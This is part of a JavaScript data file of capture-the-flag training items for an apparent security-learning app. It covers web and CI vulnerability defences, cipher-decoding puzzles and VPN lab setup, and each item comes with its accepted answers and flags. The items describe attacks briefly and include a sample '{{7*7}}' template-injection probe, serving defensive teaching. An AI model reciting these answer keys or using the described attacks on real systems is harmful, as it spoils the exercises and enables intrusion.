      "lesson": "Always require OAuth 2.1 PKCE (code_challenge_method=S256) on mobile, SPA, and desktop apps to prevent authorization-code theft."
    },
    {
      "num": 183,
      "id": "CTF-183",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "domain": "Bounty Triage Ops",
      "title": "Bounty #39: Server-Side Template Injection (SSTI) Defense",
      "prompt": "Bounty Report #B-39: Passing user-controlled text directly into Jinja2 Template(user_input).render() lets \"{{7*7}}\" evaluate to 49 and escalate to RCE. How do you pass user data safely to templates?",
      "answers": [
        "template variable",
        "context variable",
        "sandbox",
        "never concatenate template",
        "render_template"
      ],
      "hint": "Pass user strings strictly as data _______ variables (e.g. render_template(\"page.html\", name=user_input)), never as template source!",
      "toolHint": "bounties",
      "lesson": "Keep template syntax strictly developer-owned and bind user input exclusively as escaped context data variables."
    },
    {
      "num": 184,
      "id": "CTF-184",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "domain": "Bounty Triage Ops",
      "title": "Bounty #40: Subdomain Cookie Tossing Defense",
      "prompt": "Bounty Report #B-40: A compromised blog at blog.company.dev sets a malicious session cookie scoped to Domain=.company.dev, overwriting app.company.dev's login session. Which 8-character cookie prefix guarantees a cookie is host-only, Secure, and Path=/?",
      "answers": [
        "__host-",
        "__host"
      ],
      "hint": "Starts with two underscores: __Host- (case-sensitive prefix).",
      "toolHint": "bounties",
      "lesson": "Prefixing critical session cookies with __Host- forces browsers to enforce Secure, Path=/, and strict host-only scoping."
    },
    {
      "num": 185,
      "id": "CTF-185",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "domain": "Bounty Triage Ops",
      "title": "Bounty #41: WebSocket Cross-Site Hijacking (CSWSH)",
      "prompt": "Bounty Report #B-41: A cookie-authenticated wss://api.app.dev/socket ignores the HTTP Upgrade Origin header, letting any malicious website open a live socket as the victim. Which header must the WebSocket server strictly allowlist on handshake?",
      "answers": [
        "origin",
        "origin header"
      ],
      "hint": "6-letter HTTP request header sent by browsers during WebSocket handshake.",
      "toolHint": "bounties",
      "lesson": "Validate the Origin header on WebSocket upgrades AND require a short-lived anti-CSRF ticket or Bearer token."
    },
    {
      "num": 186,
      "id": "CTF-186",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "domain": "Bounty Triage Ops",
      "title": "Bounty #42: ReDoS (Regular Expression DoS) Triage",
      "prompt": "Bounty Report #B-42: Submitting \"aaaaaaaaaaaaaaaaaaaaaaaaa!\" to an email validator using regex \"^(a+)+$\" freezes the single-threaded Node.js event loop at 100% CPU. Name this 5-letter denial-of-service class.",
      "answers": [
        "redos",
        "catastrophic backtracking"
      ],
      "hint": "5-letter acronym: Regular Expression Denial of Service.",
      "toolHint": "bounties",
      "lesson": "Avoid nested quantifiers like (a+)+, bound input string length before regex checks, or use linear-time RE2 engines."
    },
    {
      "num": 187,
      "id": "CTF-187",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "domain": "Bounty Triage Ops",
      "title": "Bounty #43: Insecure Deserialization RCE (Java/Python)",
      "prompt": "Bounty Report #B-43: A Flask API loads session cookies with Python pickle.loads(), granting immediate remote code execution to anyone who modifies the cookie. What safe data-only format replaces pickle/Java ObjectInputStream?",
      "answers": [
        "json",
        "signed json",
        "protobuf"
      ],
      "hint": "4-letter data-only interchange format (never deserialize untrusted pickle/YAML.load/ObjectInputStream!).",
      "toolHint": "bounties",
      "lesson": "Never call pickle.loads(), yaml.load(), or PHP unserialize() on untrusted input — use strict JSON schemas plus HMAC signing."
    },
    {
      "num": 188,
      "id": "CTF-188",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "domain": "Bounty Triage Ops",
      "title": "Bounty #44: GraphQL Batching Brute-Force Bypass",
      "prompt": "Bounty Report #B-44: A 5-attempt/min HTTP rate limiter on /graphql is bypassed by packing 500 aliased login mutations into ONE single HTTP POST request! What GraphQL defense blocks alias/batch abuse?",
      "answers": [
        "query cost",
        "complexity limit",
        "disable batching",
        "alias limit",
        "depth limit"
      ],
      "hint": "Enforce GraphQL _____ cost / complexity & alias count limits plus per-operation rate limiting.",
      "toolHint": "bounties",
      "lesson": "Count rate limits per GraphQL resolver operation rather than solely per HTTP request, and cap alias count + query complexity."
    },
    {
      "num": 189,
      "id": "CTF-189",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "domain": "Codec & Crypto Lab",
      "title": "Caesar Brute-Force Recovery (Unknown Shift)",
      "prompt": "Codec Lab -> An intercepted C2 banner was Caesar-shifted by an unknown offset: \"WXYXGWMAXZKBW\". Run built-in \"caesar-brute WXYXGWMAXZKBW\" to spot the readable English phrase!",
      "answers": [
        "defendthegrid",
        "fs{defendthegrid}"
      ],
      "hint": "Run built-in tool: caesar-brute <ciphertext> and scan all 25 shifts!",
      "toolHint": "caesar-brute",
      "lesson": "Automated Caesar brute-forcing reveals any rotated English keyword in milliseconds without external websites."
    },
    {
      "num": 190,
      "id": "CTF-190",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "domain": "Codec & Crypto Lab",
      "title": "HMAC-SHA256 Webhook Integrity Check",
      "prompt": "Codec Lab -> Verify your understanding of webhook signing! Use TerminalDeck's built-in \"hmac fs-key webhook-ok\" tool and submit the first 8 hex characters of the computed HMAC-SHA256 digest.",
      "answers": [
        "f458480d",
        "f458480dbbf259b532638370a1281e4a9787e2363b345930cd9a4fb017298e13"
      ],
      "hint": "Run built-in tool: hmac fs-key webhook-ok -> submit first 8 hex characters!",
      "toolHint": "hmac",
      "lesson": "Keyed HMAC-SHA256 guarantees both integrity and authenticity — unlike plain SHA-256, an attacker without the secret key cannot forge a valid tag."
    },
    {
      "num": 191,
      "id": "CTF-191",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "domain": "Bounty Triage Ops",
      "title": "Bounty #45: Smart Contract Reentrancy Defense (Web3)",
      "prompt": "Bounty Report #B-45: A Solidity vault transfers ETH via call{value: bal}(\"\") BEFORE setting balances[msg.sender] = 0, letting a malicious fallback drain the entire treasury. Name the 3-word Solidity defensive pattern (Checks-_______-Interactions).",
      "answers": [
        "checks-effects-interactions",
        "cei",
        "reentrancyguard",
        "checks effects interactions"
      ],
      "hint": "Update state BEFORE external calls: Checks-_______-Interactions (or ReentrancyGuard).",
      "toolHint": "bounties",
      "lesson": "Enforcing Checks-Effects-Interactions + OpenZeppelin ReentrancyGuard eliminates classic Web3 reentrancy drains."
    },
    {
      "num": 192,
      "id": "CTF-192",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "domain": "Bounty Triage Ops",
      "title": "Bounty #46: GitHub Actions pull_request_target Pwn Request",
      "prompt": "Bounty Report #B-46: A CI workflow uses trigger \"pull_request_target\" and then checks out and runs npm install on untrusted fork PR code with write GITHUB_TOKEN secrets! Which safer trigger runs fork PRs read-only without repo secrets?",
      "answers": [
        "pull_request"
      ],
      "hint": "Standard 12-character GitHub Actions PR trigger without \"_target\".",
      "toolHint": "bounties",
      "lesson": "Never checkout and execute untrusted fork code inside a privileged pull_request_target workflow; use read-only pull_request triggers."
    },
    {
      "num": 193,
      "id": "CTF-193",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "domain": "Bounty Triage Ops",
      "title": "Bounty #47: Android Exported Activity / ContentProvider Leak",
      "prompt": "Bounty Report #B-47: A banking Android APK sets android:exported=\"true\" on an internal WebView activity without permission guards, letting malware apps steal auth tokens. What attribute value locks internal Android components?",
      "answers": [
        "false",
        "android:exported=\"false\"",
        "exported=false"
      ],
      "hint": "Boolean value: android:exported=\"_____\" (plus explicit signature-level permissions).",
      "toolHint": "bounties",
      "lesson": "Set android:exported=\"false\" on all internal activities, services, broadcast receivers, and content providers unless explicitly required."
    },
    {
      "num": 194,
      "id": "CTF-194",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "domain": "Bounty Triage Ops",
      "title": "Bounty #48: Cache Deception Profile Token Theft",
      "prompt": "Bounty Report #B-48: Tricking a logged-in user to visit \"/account/settings/avatar.css\" causes a misconfigured CDN to cache their private HTML profile page as a public static stylesheet! Name this 3-word attack (Web _____ Deception).",
      "answers": [
        "web cache deception",
        "cache deception"
      ],
      "hint": "Three words: Web _____ Deception.",
      "toolHint": "bounties",
      "lesson": "Send Cache-Control: private, no-store on all authenticated responses and configure CDNs to respect origin Cache-Control over URL extensions."
    },
    {
      "num": 195,
      "id": "CTF-195",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "domain": "Bounty Triage Ops",
      "title": "Bounty #49: JWT jku / kid Header Injection Defense",
      "prompt": "Bounty Report #B-49: A backend fetches the public JWK key dynamically from whatever URL appears in the JWT \"jku\" header (or loads SQL/file paths from \"kid\"), letting attackers sign forged admin tokens with their own key! How do you fix jku/kid injection?",
      "answers": [
        "pin jwks",
        "allowlist jku",
        "ignore jku",
        "static key",
        "validate kid"
      ],
      "hint": "Ignore untrusted jku URLs, pin trusted local/allowlisted JWKS endpoints, and strictly ________ kid against an allowlist.",
      "toolHint": "bounties",
      "lesson": "Never fetch cryptographic verification keys from attacker-controlled JWT header URLs (jku/x5u) or pass kid into raw file/SQL lookups."
    },
    {
      "num": 196,
      "id": "CTF-196",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "domain": "Bounty Triage Ops",
      "title": "Bounty #50: CVSS v3.1 Scope-Changed XSS Scoring",
      "prompt": "Bounty Report #B-50: Run TerminalDeck's built-in CVSS v3.1 engine on a Stored XSS affecting victim browsers (\"cvss AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N\"). Submit the exact numeric Base Score (e.g. 5.4).",
      "answers": [
        "5.4",
        "5.4 medium",
        "medium 5.4"
      ],
      "hint": "Run built-in tool: cvss AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N",
      "toolHint": "cvss",
      "lesson": "Understanding Scope Changed (S:C) accurately distinguishes browser-impacting XSS bugs from server-only vulnerabilities during triage."
    },
    {
      "num": 197,
      "id": "CTF-197",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "domain": "Codec & Crypto Lab",
      "title": "Quad-Layer Cipher Boss (Base32 -> Rev -> ROT47)",
      "prompt": "Codec Lab Boss -> Intercepted vault shard layered 3 times: \"JYSCI7TRGBZHI436OIYHG4BGEJGCI5I=\". Chain b32dec -> rev -> rot47 inside TerminalDeck!",
      "answers": [
        "fs{quad_codec_boss}",
        "quad_codec_boss"
      ],
      "hint": "Chain built-in tools: b32dec <tok> -> rev <out> -> rot47 <out>",
      "toolHint": "b32dec",
      "lesson": "Chaining Base32, reversal, and ROT47 offline inside TerminalDeck builds real-world malware deobfuscation muscle memory."
    },
    {
      "num": 198,
      "id": "CTF-198",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "domain": "Codec & Crypto Lab",
      "title": "JWT + Vigenere Multi-Stage Bounty Artifact",
      "prompt": "Elite Artifact -> JWT: \"eyJhbGciOiJFZERTQSIsIm9wIjoiQk9VTlRZLTE5OCJ9.eyJzaWciOiJSTFpTRVVNWkJGWlhGQUcifQ.ok\". Decode JWT (\"jwtdec\") then run \"vigenere-dec SHIELD <sig>\"!",
      "answers": [
        "zerotrustbounty",
        "fs{zerotrustbounty}"
      ],
      "hint": "Run: jwtdec <jwt> -> vigenere-dec SHIELD <sig>",
      "toolHint": "jwtdec",
      "lesson": "Combining structured token inspection with cipher analysis mimics real incident response on obfuscated C2/API payloads."
    },
    {
      "num": 199,
      "id": "CTF-199",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "domain": "Codec & Crypto Lab",
      "title": "Repeating-Key XOR + Base64 Payload Triage",
      "prompt": "Elite Artifact -> Captured hex stream XORed with key \"APEX\" over Base64: \"13 3c 0b 6f 10 61 0f 02 14 16 17 08 19 60 13 17 13 60 29 17 13 05 13 0b 27 01 78 65\". Chain \"xor APEX <hex>\" -> \"b64dec <out>\"!",
      "answers": [
        "fs{crypto_engineer}",
        "crypto_engineer"
      ],
      "hint": "Chain: xor APEX <hex> -> b64dec <output>",
      "toolHint": "xor",
      "lesson": "Deobfuscating multi-stage XOR + Base64 loaders cleanly offline is a core skill for malware analysts and DFIR responders."
    },
    {
      "num": 200,
      "id": "CTF-200",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "domain": "Grandmaster Finale // World Key",
      "title": "BIG ARENA CAPSTONE (200/210): World Master Key Synthesis",
      "prompt": "ULTIMATE CIPHER SYNTHESIS: Unwrap the multi-layer World Master Key \"fVdPSUxEXzAwMl9JVkdIWk5XTVpJVHtIVQ==\" (b64dec -> rev -> atbash) using TerminalDeck's offline Codec Lab!",
      "answers": [
        "fs{grandmaster_200_world}",
        "grandmaster_200_world"
      ],
      "hint": "Chain: b64dec <token> -> rev <out> -> atbash <out> -> flag <result>",
      "toolHint": "b64dec",
      "lesson": "Chaining multi-layer decodings offline in TerminalDeck without pasting secrets into external websites is essential OPSEC for senior analysts."
    },
    {
      "num": 201,
      "id": "CTF-201",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "domain": "VPN Setup & Lab Ops",
      "title": "Lab VPN #01 — WireGuard Default UDP Port",
      "prompt": "Before accessing isolated Virtual Cyber-Range VMs (10.10.x.x), professionals establish a WireGuard VPN tunnel (run \"vpn-guide\" & \"vpn-gen\"). What is WireGuard's standard UDP listening port?",
      "answers": [
        "51820",
        "udp/51820",
        "port 51820"
      ],
      "hint": "Run \"vpn-guide\" or \"vpn-gen wireguard\" inside TTY0 to inspect the Endpoint port.",
      "toolHint": "vpn-guide",
      "lesson": "WireGuard operates silently over UDP/51820 by default and drops unauthenticated packets without replying, thwarting port scanners."
    },
    {
      "num": 202,
      "id": "CTF-202",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "domain": "VPN Setup & Lab Ops",
      "title": "Lab VPN #02 — Split-Tunnel Subnet Directive",
      "prompt": "When configuring a Cyber-Range WireGuard .conf file so ONLY 10.10.0.0/16 lab traffic routes through the VPN (instead of hijacking your home internet), which [Peer] directive specifies routed subnets?",
      "answers": [
        "allowedips",
        "allowed_ips",
        "allowed ips"
      ],
      "hint": "Inspect the [Peer] section from \"vpn-gen wireguard\" — starts with Allowed...",
      "toolHint": "vpn-gen",
      "lesson": "AllowedIPs = 10.10.0.0/16 creates a clean split-tunnel for HackTheBox-style Cyber-Range training without breaking host internet routing."
    },
    {
      "num": 203,
      "id": "CTF-203",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "domain": "VPN Setup & Lab Ops",
      "title": "Lab VPN #03 — Linux WireGuard Bring-Up Command",
      "prompt": "On Linux / CyberDeckOS, after saving /etc/wireguard/wg0.conf with chmod 600, which two-word command brings the wg0 VPN interface online? (Format: \"wg-quick up wg0\")",
      "answers": [
        "wg-quick up wg0",
        "sudo wg-quick up wg0"
      ],
      "hint": "Run \"vpn-guide\" in TTY0 to review the exact Linux interface bring-up command.",
      "toolHint": "vpn-guide",
      "lesson": "wg-quick parses [Interface]/[Peer] blocks, sets PrivateKey, assigns the tunnel IP, applies AllowedIPs routes, and configures DNS cleanly."
    },
    {
      "num": 204,
      "id": "CTF-204",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "domain": "VPN Setup & Lab Ops",
      "title": "Lab VPN #04 — OpenVPN Authenticated Cipher Suite",
      "prompt": "Modern OpenVPN (.ovpn) lab profiles replace legacy CBC ciphers with a 256-bit authenticated encryption mode that prevents padding oracle & tampering attacks. Name this cipher (e.g. AES-256-...).",
      "answers": [
        "aes-256-gcm",
        "aes256gcm",
        "aes-256-gcm"
      ],
      "hint": "Run \"vpn-gen openvpn\" in TTY0 to inspect the cipher directive.",
      "toolHint": "vpn-gen",
      "lesson": "AES-256-GCM provides confidentiality AND cryptographic integrity in one pass, making it the gold standard for OpenVPN 2.6+ labs."
    },
    {
      "num": 205,
      "id": "CTF-205",
      "tier": "easy",
      "tierLabel": "EASY",
      "xp": 100,
      "reqRank": 0,
      "domain": "VPN Setup & Lab Ops",
      "title": "Lab VPN #05 — Private Cyber-Range Tunnel Interface",
      "prompt": "Connect your Cyber-Range Lab VPN via \"vpn-connect wg0\" (or inside V-Display -> VPN / WG App), then run \"vpn-status\". What Linux tunnel interface name carries your 10.10.24.14/24 lab IP?",
      "answers": [
        "wg0",
        "tun0"
      ],
      "hint": "Run \"vpn-connect wg0\" followed by \"vpn-status\" inside TTY0.",
      "toolHint": "vpn-connect",
      "lesson": "Verifying your active wg0/tun0 interface IP via \"ip a show wg0\" is always Step 1 before scanning authorized Cyber-Range lab VMs."
    },
    {
      "num": 206,
      "id": "CTF-206",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "VPN Setup & Lab Ops",
      "title": "Virtual Lab #06 — DNS Leak Prevention Directive",
      "prompt": "In a WireGuard [Interface] config, which 3-letter directive forces encrypted queries through your private VPN resolver (10.10.24.1) instead of leaking domains to your local ISP?",
      "answers": [
        "dns"
      ],
      "hint": "3-letter setting inside [Interface] right under Address = ... (\"vpn-gen wireguard\").",
      "toolHint": "vpn-gen",
      "lesson": "Without an explicit tunnel DNS directive, OS resolvers often leak internal lab hostnames directly to ISP DNS servers."
    },
    {
      "num": 207,
      "id": "CTF-207",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "VPN Setup & Lab Ops",
      "title": "Virtual Lab #07 — Firewall Kill-Switch Default Policy",
      "prompt": "To prevent accidental IP leaks if your VPN tunnel drops mid-investigation, a UFW / nftables kill-switch sets default outbound traffic outside wg0 to which 4-letter action (deny / drop)?",
      "answers": [
        "deny",
        "drop",
        "reject"
      ],
      "hint": "Opposite of allow — 4 letters (deny or drop).",
      "toolHint": "vpn-guide",
      "lesson": "A strict default-deny egress firewall allowing outbound packets only on wg0 + the VPN server UDP/51820 endpoint stops clearnet leaks."
    },
    {
      "num": 208,
      "id": "CTF-208",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "VPN Setup & Lab Ops",
      "title": "Virtual Lab #08 — Lab Gateway Enumeration (lab-vpn-02)",
      "prompt": "Connect your Lab VPN (\"vpn-connect wg0\") and scan the bastion gateway (\"scan lab-vpn-02\"). Which 4-letter stateful Linux firewall utility enforces the strict egress kill-switch on lab-vpn-02?",
      "answers": [
        "nftables",
        "ufw",
        "iptables"
      ],
      "hint": "Connect VPN first (\"vpn-connect wg0\"), then run \"scan lab-vpn-02\" to read the live findings.",
      "toolHint": "scan",
      "lesson": "Scanning authorized VPN-isolated lab machines teaches real-world network enumeration and bastion hardening."
    },
    {
      "num": 209,
      "id": "CTF-209",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "domain": "VPN Setup & Lab Ops",
      "title": "Virtual Lab #09 — Zero-Trust Bastion Jump Flag",
      "prompt": "Inside isolated enterprise Cyber-Range labs, engineers connect through a hardened SSH bastion without copying private keys onto the jump host using OpenSSH ProxyJump. What single uppercase flag invokes ProxyJump (e.g. -J)?",
      "answers": [
        "-j",
        "j",
        "proxyjump"
      ],
      "hint": "ssh <flag> bastion@10.10.24.10 analyst@10.10.60.55 — single letter J.",
      "toolHint": "vpn-guide",
      "lesson": "OpenSSH -J (ProxyJump) forwards encrypted TCP streams cleanly through a bastion without ever exposing your SSH private key on the jump server."
    },
    {
      "num": 210,
      "id": "CTF-210",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "domain": "Grandmaster Finale // Zero-Trust Lab",
      "title": "VIRTUAL LAB FINALE (210/210): Zero-Trust Microsegmentation Seal",
      "prompt": "FINAL VIRTUAL LAB CAPSTONE (210/210): Connect your Lab VPN (\"vpn-connect wg0\"), enumerate \"scan lab-zero-12\", and name the 2-word defensive security architecture (\"zero trust\" or \"microsegmentation\") that verifies every identity, isolates every VLAN/VM behind encrypted tunnels, and unlocks FULL UNRESTRICTED WORLD CYBER-INTEL!",
      "answers": [
        "zero trust",
        "zero-trust",
        "microsegmentation",
        "zerotrust"
      ],
      "hint": "Run \"vpn-connect wg0\" -> \"scan lab-zero-12\" to inspect the Zero-Trust National Defense Core VM!",
      "toolHint": "scan",
      "lesson": "CONGRATULATIONS, CISO GRANDMASTER WHITE-HAT! You conquered ALL 210/210 Real-Time Training, VPN Setup, Virtual Cyber-Range & Bug Bounty Challenges (56,450 XP) — FULL UNRESTRICTED WORLD ACCESS & OFFICIAL TIER-1 WALL OF FAME ARE UNLOCKED!"
    }
  ]
};
})(window);
